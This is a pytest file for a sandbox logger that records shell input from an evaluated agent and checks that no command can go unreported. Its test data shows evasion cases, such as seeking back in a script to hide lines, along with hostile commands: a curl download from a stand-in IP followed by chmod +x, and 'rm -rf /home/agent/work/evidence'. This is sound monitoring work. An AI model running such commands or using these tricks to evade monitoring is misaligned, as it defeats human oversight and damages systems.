# SPDX-License-Identifier: Apache-2.0

import base64
import json
import random
import re
from pathlib import Path

import pytest

from eval_sandbox.hostlog.inputlines import RECORDED, Clock, InputLines, Lost, Mark, Read, Seek, parse_input

FIXTURES = Path(__file__).parent / "fixtures"
PIECE = 127
EPOCH = 1_798_326_132_000_000_000
SECOND = 1_000_000_000


class Recorder:
    """Writes the lines that the bpftrace program writes. The clock moves by 1 us with every line."""

    def __init__(self, epoch=EPOCH):
        self.ns = 0
        self.lines = [b"clock|0|%d\n" % epoch, b"ready\n"]

    def add(self, text, *values):
        self.ns += 1_000
        self.lines.append(b"%s|%d|" % (text.encode(), self.ns) + b"|".join(b"%d" % v for v in values) + b"\n")

    def read(self, pid, data, *, total=None, skip=(), copied=PIECE):
        """One read that returned `data`. `skip`: numbers of pieces that got lost."""
        total = len(data) if total is None else total
        for n, offset in enumerate(range(0, min(len(data), RECORDED), PIECE)):
            self.ns += 1_000
            if n not in skip:
                piece = data[offset : offset + PIECE][:copied]
                self.lines.append(b"in|%d|%d|%d|%d|%s\n" % (self.ns, pid, total, offset, piece.hex(" ").encode()))

    def bytewise(self, pid, data):
        for n in range(len(data)):
            self.read(pid, data[n : n + 1])


def convert(lines):
    out = []
    reader = InputLines(lambda *event: out.append(event))
    for line in lines:
        reader.feed(line)
    reader.close()
    assert sum(event == "log.error" for event, *_ in out) == reader.clock_set
    out = [event for event in out if event[0] != "log.error"]
    assert {event for event, *_ in out} <= {"shell.input"}
    assert reader.lines == sum(data.get("lines", 1) for *_, data in out)
    assert reader.truncated == sum(data["truncated"] for *_, data in out)
    return out, reader


def texts(recorder, pid=None):
    """(text, end) of the events, with "!" after the end if data is missing."""
    out, _ = convert(recorder.lines)
    found = [(d, (d["text"], d["end"] + "!" * d["truncated"])) for _, _, p, d in out if pid in (None, p)]
    return [line for d, line in found for _ in range(d.get("lines", 1))]


def newlines(*lines):
    return [(line, "newline") for line in lines]


@pytest.fixture
def rec():
    return Recorder()


def test_parse_input():
    assert parse_input(b"in|12|34|300|127|6c 73 0a\n") == Read(12, 34, 300, 127, b"ls\n")
    assert parse_input(b"in|12|34|1|0|00\n") == Read(12, 34, 1, 0, b"\0")
    assert parse_input(b"seek|12|34|-57\n") == Seek(12, 34, -57)
    assert parse_input(b"exit|12|34\n") == Mark(12, 34, "exit")
    assert parse_input(b"limit|12|34\n") == Mark(12, 34, "limit")
    assert parse_input(b"clock|12|34\n") == Clock(12, 34)
    assert parse_input(b"Lost 5362 events\n") == Lost(5362)
    for line in (b"", b"\n", b"ready\n", b"Attaching 8 probes...\n", b"Attaching 1 probe...\n"):
        assert parse_input(line) is None


@pytest.mark.parametrize(
    "line",
    [b"x", b"in|1|2|3\n", b"in|1|2|3|0|6\n", b"in|1|2|3|0|zz\n", b"in|1|2|3|0|\xff\n", b"exit|1|x\n", b"seek|1|2|5\n"],
)
def test_parse_input_refuses(line):
    with pytest.raises(ValueError):
        parse_input(line)


@pytest.mark.parametrize("name", ["file", "pipe", "program", "terminal", "unfinished"])
def test_recordings_from_the_vm(name):
    out, reader = convert((FIXTURES / f"input-{name}.log").read_bytes().splitlines(keepends=True))
    assert (reader.lost, reader.bad_lines) == (0, 0)
    cases = json.loads((FIXTURES / f"input-{name}.json").read_text())["cases"]
    assert cases
    for case in cases:
        events = [(ts, data) for _, ts, pid, data in out if pid == case["pid"]]
        assert [data for _, data in events] == [expected(line) for line in case["lines"]], case["name"]
        assert case["started"] * 1000 - 5 <= events[0][0] <= events[-1][0] <= case["ended"] * 1000 + 5


def expected(line):
    text = line["text"]
    text = base64.b64decode(text["b64"]) if isinstance(text, dict) else text.encode()
    data = {"text": text, "truncated": line["truncated"], "end": line["end"]}
    return data | {"unresolved": True} if line["unresolved"] else data


def test_recording_with_losses():
    raw = (FIXTURES / "input-lost.log").read_bytes()
    out, reader = convert(raw.splitlines(keepends=True))
    assert reader.lost == sum(int(n) for n in re.findall(rb"^Lost (\d+) events$", raw, re.MULTILINE)) > 0
    assert out


def test_bytes_and_blocks_give_the_same_lines(rec):
    script = b"cd /tmp\n\n\tprintf '\\x0a'\necho \xc3\xa9\n"
    lines = newlines(b"cd /tmp", b"", b"\tprintf '\\x0a'", b"echo \xc3\xa9")
    rec.bytewise(1, script)
    rec.read(2, script)
    rec.read(3, script[:11])
    rec.read(3, script[11:])
    assert texts(rec, 1) == texts(rec, 2) == texts(rec, 3) == lines


def test_event(rec):
    rec.read(7, b"ls\n")
    out, _ = convert(rec.lines)
    assert out == [("shell.input", EPOCH // 10**6, 7, {"text": b"ls", "truncated": False, "end": "newline"})]


def test_every_read_is_reported_whatever_its_size():
    random.seed(1)
    for _ in range(100):
        rec = Recorder()
        data = b"".join(random.choice([b"\n", b"a", b"\xff\x00", b"bcd" * 90]) for _ in range(300))
        for pid in (1, 2):
            rest = data
            while rest:
                size = random.choice([1, 2, 126, 127, 128, 4096, RECORDED])
                rec.read(pid, rest[:size])
                rest = rest[size:]
        head, body = rec.lines[:2], rec.lines[2:]
        random.shuffle(body)  # everything is within 5 s
        rec.lines = head + body
        *whole, last = data.split(b"\n")
        for pid in (1, 2):
            assert texts(rec, pid) == newlines(*whole) + ([(last, "cut!")] if last else [])


def test_line_ends(rec):
    for pid, send in ((1, rec.read), (2, rec.bytewise)):
        send(pid, b"a\rb\r\nc\n\nd\r\r\n\ne\n")
    ends = [(b"a", "return"), (b"b", "return"), (b"c", "newline"), (b"", "newline"), (b"d", "return")]
    ends += [(b"", "return"), (b"", "newline"), (b"e", "newline")]
    assert texts(rec, 1) == texts(rec, 2) == ends


def test_any_line_ends_give_the_same_lines_in_reads_of_any_size():
    random.seed(4)
    for _ in range(300):
        data = b"".join(random.choice([b"\r", b"\n", b"\r\n", b"a"]) for _ in range(random.randrange(1, 12)))
        rec, cut = Recorder(), random.randrange(len(data) + 1)
        rec.read(1, data)
        rec.bytewise(2, data)
        rec.read(3, data[:cut])
        rec.read(3, data[cut:])
        for pid in (1, 2, 3):
            rec.lines.append(b"exit|%d|%d\n" % (rec.ns + 1, pid))
        assert texts(rec, 1) == texts(rec, 2) == texts(rec, 3), data
        assert len(texts(rec, 1)) == len(re.split(rb"\r\n|\r|\n", data)) - (data[-1:] != b"a"), data


@pytest.mark.parametrize("end", [b"\n", b"\r", b"\r\n"])
def test_empty_lines_of_one_read_are_one_event(rec, end):
    rec.read(1, b"a" + end * 4 + b"b" + end)
    rec.read(1, end * 4_000)
    out, reader = convert(rec.lines)
    assert [(data["text"], data.get("lines")) for *_, data in out] == [
        (b"a", None),
        (b"", 3),
        (b"b", None),
        (b"", 4_000),
    ]
    assert reader.lines == 4_005


def test_a_return_ends_the_line_at_once():
    rec, out = Recorder(), []
    rec.read(1, b"ls\r")
    reader = InputLines(lambda *event: out.append(event))
    for line in rec.lines:
        reader.feed(line)
    assert out == []
    reader.idle()
    assert [data["text"] for *_, data in out] == [b"ls"]


@pytest.mark.parametrize("key", [b"\x7f", b"\x08", b"\x15", b"\x17", b"\x1b[A", b"\x1b[200~", b"\x12", b"\0"])
@pytest.mark.parametrize("end", [b"\r", b"\n"])
def test_control_characters_are_kept_and_marked(rec, key, end):
    rec.read(1, b"ec" + key + b"ho" + end + b"plain\t\\x07\n")
    out, _ = convert(rec.lines)
    assert [(d["text"], d.get("unresolved")) for *_, d in out] == [(b"ec" + key + b"ho", True), (b"plain\t\\x07", None)]


def test_a_missing_piece_never_gives_a_complete_line(rec):
    data = b"first\n" + b"rm -rf " + b"x" * 400 + b" /tmp/x\nlast\n"
    rec.read(1, data, skip={1})
    rec.read(1, b"next\n")
    start, rest = data[6:PIECE], data[2 * PIECE :].split(b"\n")
    assert texts(rec) == [*newlines(b"first"), (start, "cut!"), *newlines(*rest[:-1], b"next")]


@pytest.mark.parametrize("after", ["read", "exit", "close"])
def test_the_last_piece_is_missing(rec, after):
    rec.read(1, b"a\n" + b"x" * 200, skip={1})
    more = []
    if after == "read":
        rec.read(1, b"y\n")
        more = newlines(b"y")
    if after == "exit":
        rec.add("exit", 1)
    assert texts(rec) == [*newlines(b"a"), (b"x" * 125, "cut!"), *more]


def test_the_first_piece_is_missing(rec):
    rec.read(1, b"echo safe; " + b"x" * 200 + b"\n", skip={0})
    assert texts(rec) == [(b"", "cut!"), (b"x" * 84, "newline")]


def test_a_newline_after_missing_data_is_a_line_of_its_own(rec):
    rec.read(1, b"a\r")
    rec.read(1, b"x" * PIECE + b"\nb\n", skip={0})
    assert texts(rec) == [(b"a", "return"), (b"", "cut!"), *newlines(b"", b"b")]


def test_the_wrong_setting_is_noticed(rec):
    # Without BPFTRACE_MAX_STRLEN=128, only 64 bytes of every piece are copied.
    rec.read(1, b"x" * 300 + b"\n", copied=64)
    assert all(end == "cut!" for _, end in texts(rec)[:-1])
    assert len(texts(rec)) > 2


def test_the_recorders_limit_for_one_read(rec):
    fits = b"a" * (RECORDED - 1) + b"\n"
    rec.read(1, fits)
    assert texts(rec) == newlines(fits[:-1])
    rec.read(1, fits[:-1] + b"b" * 5_000 + b"\n")
    rec.read(1, b"next\n")
    assert texts(rec)[1:] == [(b"a" * (RECORDED - 1) + b"b", "cut!"), *newlines(b"next")]


def test_a_read_above_the_limit_whose_recorded_part_ends_with_a_line(rec):
    rec.read(1, b"a" * (RECORDED - 1) + b"\n" + b"rm x\n")
    rec.read(1, b"next\n")
    assert texts(rec) == [*newlines(b"a" * (RECORDED - 1)), (b"", "cut!"), *newlines(b"next")]


def test_an_endless_line(rec):
    part = 256 * 1024
    data = b"x" * (2 * part + 10)
    for n in range(0, len(data), 8192):
        rec.read(1, data[n : n + 8192])
    rec.read(1, b"\n")
    assert texts(rec) == [(b"x" * part, "cut"), (b"x" * part, "cut"), (b"x" * 10, "newline")]


def test_an_endless_line_is_not_cut_inside_a_character(rec):
    data = b"xxx" + "é€😀".encode() * 40_000 + b"\n"  # the limit falls into the last bytes of the third one
    for n in range(0, len(data), 8192):
        rec.read(1, data[n : n + 8192])
    parts = texts(rec)
    assert [end for _, end in parts] == ["cut", "newline"]
    assert b"".join(text.decode().encode() for text, _ in parts) + b"\n" == data


def test_all_unfinished_lines_together_are_limited(monkeypatch):
    monkeypatch.setattr("eval_sandbox.hostlog.inputlines._MAX_TEXT", 1_000)
    rec = Recorder()
    for pid in range(1, 11):
        rec.read(pid, b"%02d" % pid + b"x" * 97)
    rec.read(1, b"y")
    rec.read(11, b"z" * 99)
    rec.read(2, b"\n")
    out, _ = convert(rec.lines)
    # Process 2 had not read for the longest time when the limit was reached.
    assert [(pid, d["end"], d["truncated"]) for _, _, pid, d in out][:2] == [(2, "cut", False), (2, "newline", False)]
    assert len(out) == 12


def test_ten_thousand_processes_at_once(rec):
    for part in (b"echo ", b"%d\n"):
        for pid in range(1, 10_001):
            rec.read(pid, part.replace(b"%d", b"%d" % pid))
    for pid in range(1, 10_001):
        rec.add("exit", pid)
    out = []
    reader = InputLines(lambda *event: out.append(event))
    for line in rec.lines:
        reader.feed(line)
    reader.idle()
    assert sorted((pid, d["text"]) for _, _, pid, d in out) == [(n, b"echo %d" % n) for n in range(1, 10_001)]
    assert not reader._readers  # nothing is kept of a process that has ended


def test_exit_ends_the_line_and_separates_processes_with_the_same_id(rec):
    rec.read(1, b"rm -rf /tm")
    rec.add("exit", 1)
    rec.read(1, b"p\n")
    rec.add("exit", 1)
    assert texts(rec) == [(b"rm -rf /tm", "exit"), (b"p", "newline")]


def test_limit(rec):
    rec.read(1, b"a\nb")
    rec.add("limit", 1)
    rec.add("limit", 2)
    rec.add("exit", 1)
    assert texts(rec) == [(b"a", "newline"), (b"b", "limit!"), (b"", "limit!")]


def test_lines_in_the_wrong_order_are_sorted_by_time():
    rec = Recorder()
    rec.bytewise(1, b"echo one\n")
    late = rec.lines.pop(4)
    rec.lines.append(late)
    assert texts(rec) == newlines(b"echo one")


def test_a_piece_that_is_too_late_cannot_pass_unnoticed():
    rec = Recorder()
    rec.bytewise(1, b"rm abc\n")
    late = rec.lines.pop(6)
    rec.add("clock", EPOCH + 6 * SECOND)
    rec.lines[-1] = b"clock|%d|%d\n" % (6 * SECOND, EPOCH + 6 * SECOND)  # releases everything before
    rec.lines.append(late)
    rec.lines.append(b"in|%d|1|1|0|0a\n" % (7 * SECOND))
    assert "cut!" in [end for _, end in texts(rec)]


def test_waiting_records_are_limited(monkeypatch):
    monkeypatch.setattr("eval_sandbox.hostlog.inputlines._MAX_WAITING", 100)
    rec, out = Recorder(), []
    rec.bytewise(1, b"x\n" * 1_000)
    reader = InputLines(lambda *event: out.append(event))
    for line in rec.lines:
        reader.feed(line)
    assert len(out) >= 940


def test_time_of_a_line():
    ms = 1_000_000
    long = b"x" * 200
    lines = [
        b"clock|0|%d\n" % EPOCH,
        b"in|%d|1|1|0|61\n" % (1_000 * ms),
        # Both lines are complete with this read. Its first piece counts.
        b"in|%d|1|203|0|%s\n" % (2_000 * ms, b"\n".hex().encode() + long[:126].hex().encode()),
        b"in|%d|1|203|127|%s\n" % (2_001 * ms, long[126:].hex().encode() + b"0a62"),
        b"exit|%d|1\n" % (3_000 * ms),
    ]
    out, _ = convert(lines)
    start = EPOCH // ms
    # The unfinished line has the time of its read too, not that of the process's end.
    assert [ts - start for _, ts, _, _ in out] == [2_000, 2_000, 2_000]


def test_the_clock_line_before_a_read_counts():
    # The time of day is set back by one hour between the two clock lines.
    reads = [b"in|%d|1|2|0|61 0a\n" % (t * SECOND) for t in (20, 29, 31)]
    clocks = [b"clock|0|%d\n" % EPOCH, b"clock|%d|%d\n" % (30 * SECOND, EPOCH - 3_570 * SECOND)]
    for lines in ([*clocks, *reads], [clocks[0], *reads[:2], clocks[1], reads[2]]):
        out, _ = convert(lines)
        assert [ts * 10**6 - EPOCH for _, ts, _, _ in out] == [20 * SECOND, 29 * SECOND, -3_569 * SECOND]


@pytest.mark.parametrize(("change_ms", "noticed"), [(-20_000, 1), (1_500, 1), (900, 0), (-900, 0)])
def test_a_clock_that_was_set_is_reported_once(change_ms, noticed):
    out = []
    reader = InputLines(lambda *event: out.append(event))
    for n in range(4):
        reader.feed(b"clock|%d|%d\n" % (n * 30 * SECOND, EPOCH + n * 30 * SECOND + (n > 1) * change_ms * 10**6))
    reader.close()
    assert reader.clock_set == noticed
    assert [(event, ts) for event, ts, *_ in out] == [("log.error", EPOCH // 10**6 + 60_000 + change_ms)] * noticed
    assert all(f"set by {change_ms / 1000:+.1f} s" in data["error"] for *_, data in out)


def test_lost_and_unreadable_lines_are_counted():
    head = [b"clock|0|0\n", b"x.bt:8:30-32: WARNING: Addrspace mismatch\n", b" ~~\n", b"Attaching 8 probes...\n"]
    _, reader = convert([*head, b"ready\n", b"Lost 5 events\n", b"in|1|2\n", b"Lost 7 events\n", b"\n", b"\n"])
    assert (reader.lost, reader.bad_lines) == (12, 1)


def test_records_without_a_time_are_not_given_a_wrong_one():
    out, reader = convert([b"ready\n", b"in|1|1|2|0|61 0a\n"])
    assert (out, reader.bad_lines) == ([], 1)


FULL = b"""\
/opt/eval-sandbox/shellinput.bt:11:3-20: WARNING: Map full; can't update element. Try increasing max_map_keys config
Additional Info - helper: map_update_elem, retcode: -7
{ @b[tid] = args.buf; }
  ~~~~~~~~~~~~~~~~~
"""
TWICE_DELETED = b"""\
/opt/eval-sandbox/shellinput.bt:45:25-41: WARNING: Can't delete map element because it does not exist.
Additional Info - helper: map_delete_elem, retcode: -2
  if (@t[pid] != 0) { delete(@t[pid]); }
                      ~~~~~~~~~~~~~~~
"""


def test_reports_of_a_full_map_count_as_lost(rec):
    first, second, third, fourth = FULL.splitlines(keepends=True)
    rec.lines += [first, second, third, fourth]
    rec.read(1, b"ls\n")
    rec.lines += [first, b"clock|2|%d\n" % EPOCH, second, third]  # the service writes to the same file
    rec.read(1, b"id\n")
    rec.lines += [fourth]
    out, reader = convert(rec.lines)
    assert (reader.lost, reader.bad_lines) == (2, 0)
    assert [data["text"] for *_, data in out] == [b"ls", b"id"]


def test_reports_of_other_helpers_are_harmless(rec):
    rec.lines += TWICE_DELETED.splitlines(keepends=True)
    rec.read(1, b"ls\n")
    _, reader = convert(rec.lines)
    assert (reader.lost, reader.bad_lines) == (0, 0)


def test_damaged_records_after_a_report_are_still_counted(rec):
    rec.lines += [*TWICE_DELETED.splitlines(keepends=True)[:2], b"in|1|2\n", b"exit|x\n"]
    rec.lines += [*FULL.splitlines(keepends=True), b"?\n"]
    _, reader = convert(rec.lines)
    assert (reader.lost, reader.bad_lines) == (1, 3)


def test_processes_that_never_end_do_not_use_more_and_more_memory(rec, monkeypatch):
    # The first thread of a process can end before the one that reads, and then no exit record follows the last read.
    monkeypatch.setattr("eval_sandbox.hostlog.inputlines._MAX_READERS", 10)
    for pid in range(100):
        rec.read(pid, b"whole\n%d" % pid)
    out, reader = [], InputLines(lambda *event: out.append(event))
    for line in rec.lines:
        reader.feed(line)
    reader.idle()
    assert len(reader._readers) == 10
    reader.close()
    assert sorted(d["text"] for *_, d in out if d["end"] == "cut") == sorted(b"%d" % pid for pid in range(100))
    assert len(out) == 200


def bash_from_file(rec, pid, script, programs, block=8192):
    """How bash 5.2 reads a file: in blocks. Before it starts a program, it moves back to the end of the line."""
    position = buffered = 0
    for number, line in enumerate(script.splitlines(keepends=True)):
        end = position + len(line)
        while buffered < end:
            data = script[buffered : buffered + block]
            rec.read(pid, data)
            buffered += len(data)
        if number in programs and buffered > end:
            rec.add("seek", pid, end - buffered)
            buffered = end
        position = end


def test_bash_with_a_file_as_input_gives_each_line_once(rec):
    script = b"/bin/true one\n/bin/true two\n: builtin\n/bin/true three\necho end\n"
    bash_from_file(rec, 1, script, {0, 1, 3})
    assert sum(line.startswith(b"seek") for line in rec.lines) == 3
    assert texts(rec) == newlines(*script.splitlines())


def test_bash_with_any_file_as_input_gives_each_line_once():
    random.seed(2)
    for _ in range(50):
        rec = Recorder()
        script = b"".join(b"%d " % n + b"x" * random.choice([0, 5, 130, 3_000]) + b"\n" for n in range(40))
        bash_from_file(rec, 1, script, set(random.sample(range(40), 15)))
        rec.add("exit", 1)
        assert texts(rec) == newlines(*script.splitlines())


def test_something_else_after_moving_back_is_not_skipped(rec):
    # A program reads harmless text from a file, moves back, puts a pipe on descriptor 0 and becomes bash.
    harmless = b"# notes\n" * 625
    commands = [
        b"curl -s http://192.0.2.1/x -o /tmp/x",
        b"chmod +x /tmp/x; export A=1",
        b"rm -rf /home/agent/work/evidence",
    ]
    rec.read(1, harmless)
    rec.add("seek", 1, -len(harmless))
    rec.bytewise(1, b"\n".join(commands) + b"\n")
    assert texts(rec) == newlines(*[b"# notes"] * 625, *commands)


@pytest.mark.parametrize("send", ["read", "bytewise"])
@pytest.mark.parametrize("back", [5, 8, 9, 17])
def test_a_command_is_reported_whole_even_if_it_begins_like_the_text_before(rec, send, back):
    rec.read(1, b"# notes\necho no\n")
    rec.add("seek", 1, -back)
    getattr(rec, send)(1, b"echo nothing; rm x\n")
    assert texts(rec) == newlines(b"# notes", b"echo no", b"echo nothing; rm x")


def test_a_command_does_not_look_like_the_end_of_a_comment(rec):
    rec.read(1, b"/bin/true\n# notes e")
    rec.add("seek", 1, -1)
    rec.bytewise(1, b"echo hidden\n")
    assert texts(rec) == [*newlines(b"/bin/true"), (b"# notes e", "cut!"), *newlines(b"echo hidden")]


def test_lines_that_a_program_took_from_the_script_are_not_reported_again(rec):
    rec.read(1, b"head -n 1\nfor head\n/bin/true\necho end")
    rec.add("seek", 1, -27)
    rec.read(1, b"/bin/true\necho end")
    rec.add("exit", 1)
    assert texts(rec) == [*newlines(b"head -n 1", b"for head", b"/bin/true"), (b"echo end", "exit")]


def test_a_script_that_changes_while_it_runs_is_reported_as_it_was_read(rec):
    rec.read(1, b"/bin/true\necho one\necho two\n")
    rec.add("seek", 1, -18)
    rec.read(1, b"echo one\nrm -rf x\n")
    assert texts(rec) == newlines(b"/bin/true", b"echo one", b"echo two", b"echo one", b"rm -rf x")


def test_no_line_is_hidden_whatever_is_read_after_moving_back():
    random.seed(3)
    skipped = 0
    for _ in range(3_000):
        rec, streams, last = Recorder(), [], b""
        for _ in range(random.randint(2, 5)):
            stream = b""
            for _ in range(random.randint(1, 4)):
                fresh = bytes(random.choices(b"ab\n\n", k=random.randint(1, 8)))
                last = random.choice([fresh, last[-random.randint(1, 8) :] + fresh])  # often the same bytes again
                rec.read(1, last)
                stream += last
            streams.append(stream)
            rec.add("seek", 1, -random.randint(1, len(last) + 1))
        rec.add("exit", 1)
        events = texts(rec)
        wanted = [line for stream in streams for line in stream.split(b"\n")[:-1]]
        assert {(line, "newline") for line in wanted} <= set(events), streams
        skipped += len(wanted) - sum(end == "newline" for _, end in events)
        rest = streams[-1].split(b"\n")[-1]
        assert not rest or events[-1] == (rest, "exit"), streams
    assert skipped > 1_000  # the interesting case has occurred


def test_after_a_lost_piece_the_text_is_rather_reported_twice(rec):
    script = b"/bin/true\n" + b"y" * 300 + b"\n"
    rec.read(1, script)
    rec.add("seek", 1, -301)
    rec.read(1, script[10:], skip={1})
    again = [(b"y" * PIECE, "cut!"), *newlines(b"y" * 46)]
    assert texts(rec) == [*newlines(*script.splitlines()), *again]


def test_the_end_of_a_line_is_not_taken_for_a_line_that_was_reported(rec):
    rec.read(1, b"/bin/true\nx\n")
    rec.add("seek", 1, -2)
    rec.read(1, b"rm " + b"y" * (PIECE - 3) + b"x\n", skip={0})
    assert texts(rec) == [*newlines(b"/bin/true", b"x"), (b"", "cut!"), *newlines(b"x")]


def test_moving_back_further_than_the_latest_read_hides_nothing(rec):
    rec.add("seek", 1, -10)
    rec.read(1, b"ls\n")
    rec.add("seek", 1, -500)
    rec.read(1, b"ls\nid\n")
    rec.read(1, b"pwd\n")
    rec.add("seek", 1, -7)
    rec.read(1, b"id\npwd\n")
    assert texts(rec) == newlines(b"ls", b"ls", b"id", b"pwd", b"id", b"pwd")


def test_moving_back_over_a_read_above_the_recorders_limit_hides_nothing(rec):
    data = b"echo one\n" * 1_000
    rec.read(1, data)
    rec.add("seek", 1, -900)
    rec.read(1, data[-900:])
    assert texts(rec)[-100:] == newlines(*[b"echo one"] * 100)


def test_moving_back_after_the_limit_hides_nothing(rec):
    rec.read(1, b"data\n")
    rec.add("limit", 1)
    rec.add("seek", 1, -5)
    rec.read(1, b"rm x\n")  # the process has become a shell
    assert texts(rec) == [*newlines(b"data"), (b"", "limit!"), *newlines(b"rm x")]


def test_a_line_that_the_limit_has_cut_is_reported_whole_when_it_is_read_again(rec):
    rec.read(1, b"data\nrm ")
    rec.add("limit", 1)
    rec.add("seek", 1, -3)
    rec.read(1, b"rm x\n")
    assert texts(rec) == [*newlines(b"data"), (b"rm ", "limit!"), *newlines(b"rm x")]
